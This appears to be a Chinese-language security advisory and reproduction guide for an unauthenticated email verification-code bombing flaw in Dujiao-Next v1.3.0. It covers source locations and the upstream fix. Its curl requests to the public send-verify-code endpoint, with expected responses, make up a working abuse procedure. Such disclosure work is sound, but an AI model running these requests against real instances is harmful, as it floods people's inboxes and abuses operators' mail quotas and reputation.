# Dujiao-Next v1.3.0 公开发信接口 purpose 未收窄：任意邮箱验证码轰炸

## 影响
未登录即可通过公开端点 POST /api/v1/auth/send-verify-code 以 change_email_old / change_email_new 用途
对任意邮箱（含不存在的用户、注册白名单之外的域名）触发真实验证码邮件。可绕过注册用途的邮箱域名
白名单，且仅存在 per-email 发送间隔、无 IP 级限流 → 定向验证码轰炸 / 发信资源与邮箱信誉滥用。
严重度 medium（无数据直读，但发信面滥用 + 白名单语义失效）。

## 前置条件
- 目标为 Dujiao-Next（Go/Gin，Dujiao-Next Admin），v1.3.x 线或未合入上游修复的二次开发实例
- 公开端点存在：/api/v1/auth/send-verify-code（JSON 信封 {"status_code":..,"msg":..,"data":..}）
- 零账号 / 零 Cookie / 零 Authorization
- 直连执行：curl -sk --noproxy '*'（平台 mitm 代理对该类站点会 TLS EOF → 全阴性假结论）
- 串行 ≥3s；取证只用保留域（evil-mail.test / invalid.invalid），不要向真实用户邮箱发信

## 复现（四步，两个阴性对照 + 两个阳性证据）

H='https://<HOST>'
J='Content-Type: application/json'

### ① 基线对照：register 用途受邮箱域名白名单约束
curl -sS -k --noproxy '*' -X POST "$H/api/v1/auth/send-verify-code" \
  -H "$J" --data '{"email":"ctl.recon.0001@evil-mail.test","purpose":"register"}'
# 期望 200 {"status_code":400,"msg":"当前邮箱后缀不允许注册"}

### ② 用途校验在位对照（排除"随便传都放行"）
curl -sS -k --noproxy '*' -X POST "$H/api/v1/auth/send-verify-code" \
  -H "$J" --data '{"email":"ctl.recon.0001@evil-mail.test","purpose":"bogus_purpose"}'
# 期望 400 {"status_code":400,"msg":"验证码用途无效"}

### ③ 主判据：同一非白名单域，换 change_email_new 即被放行并触发发信
curl -sS -k --noproxy '*' -X POST "$H/api/v1/auth/send-verify-code" \
  -H "$J" --data '{"email":"ctl.recon.0002@evil-mail.test","purpose":"change_email_new"}'
# 漏洞成立：HTTP 200 {"status_code":0,"msg":"success","data":{"sent":true}}

### ④ 无身份/存在性校验：不存在的用户同样获准发信
curl -sS -k --noproxy '*' -X POST "$H/api/v1/auth/send-verify-code" \
  -H "$J" --data '{"email":"no-such-user-bbb@invalid.invalid","purpose":"change_email_old"}'
# {"status_code":0,"msg":"success","data":{"sent":true}}

### ⑤ 真实投递自证（per-email 间隔）
同一邮箱 4 秒内二发：
  第 1 发 → {"status_code":0,"data":{"sent":true}}
  第 2 发 → {"status_code":429,"msg":"发送过于频繁，请稍后重试"}
说明首封已落 EmailVerifyCode 记录（v1.3.0 sendVerifyCode 先 SendVerifyCode 后 codeRepo.Create），
邮件被真实投递；限流维度是邮箱，不是 IP。

### ⑥ 无 IP 级限流自证
4 个不同 invalid.invalid 邮箱连发 change_email_new → 全部 {"status_code":0,"data":{"sent":true}}，零 429。

## 判据
- 成立：③ 与 ④ 均 status_code=0 且 data.sent=true，同时 ① ② 两个阴性对照各自按预期被拒。
- 不成立：③ 也返回 400「当前邮箱后缀不允许注册」→ 该实例已收窄 purpose 白名单（已修复），停止。
- 干扰项：全程 429 = 撞 per-email 间隔（换邮箱/等待），非漏洞不成立；所有邮箱都 403/429 = 有边缘 WAF
  或 IP 级限流，此时"无 IP 限流"结论不适用，但"非白名单域可发信"仍可能成立。

## 源码定位
- v1.3.0 internal/service/user_auth_service.go:503-510
  isVerifyPurposeSupported 白名单 = {register, reset, telegram_bind, change_email_old, change_email_new}
- 同文件 150-202 的 sendVerifyCode 分支：register 走 checkRegistrationEmailDomain；
  reset / telegram_bind 检查用户存在；change_email_old / change_email_new 无任何分支，
  直接落到 sendVerifyCode。
- 设计意图：change_email_* 只应由登录态端点 /me/email/send-verify-code（SendChangeEmailCode，
  校验身份 + 换绑模式 + 新邮箱占用）发出。
- 上游修复：compare/v1.3.0...HEAD 中 22control|channel0eea
  「fix: 公开发送验证码接口不再接受更换邮箱用途」，白名单收窄为 register / reset / telegram_bind；
  v1.5.2 源码包可作修复对照。目标侧指纹为 v1.3.0（源码包逐行比对确认旧白名单在位）。

## 影响面与边界
- 只影响发信面：不能读取验证码、不能接管账号；价值在任意邮箱定向轰炸、绕过注册域名白名单、
  消耗发信配额与发信域信誉。
- 二次开发实例若自行加了 IP 级限流，轰炸放大倍数下降，但 purpose 语义越权仍成立。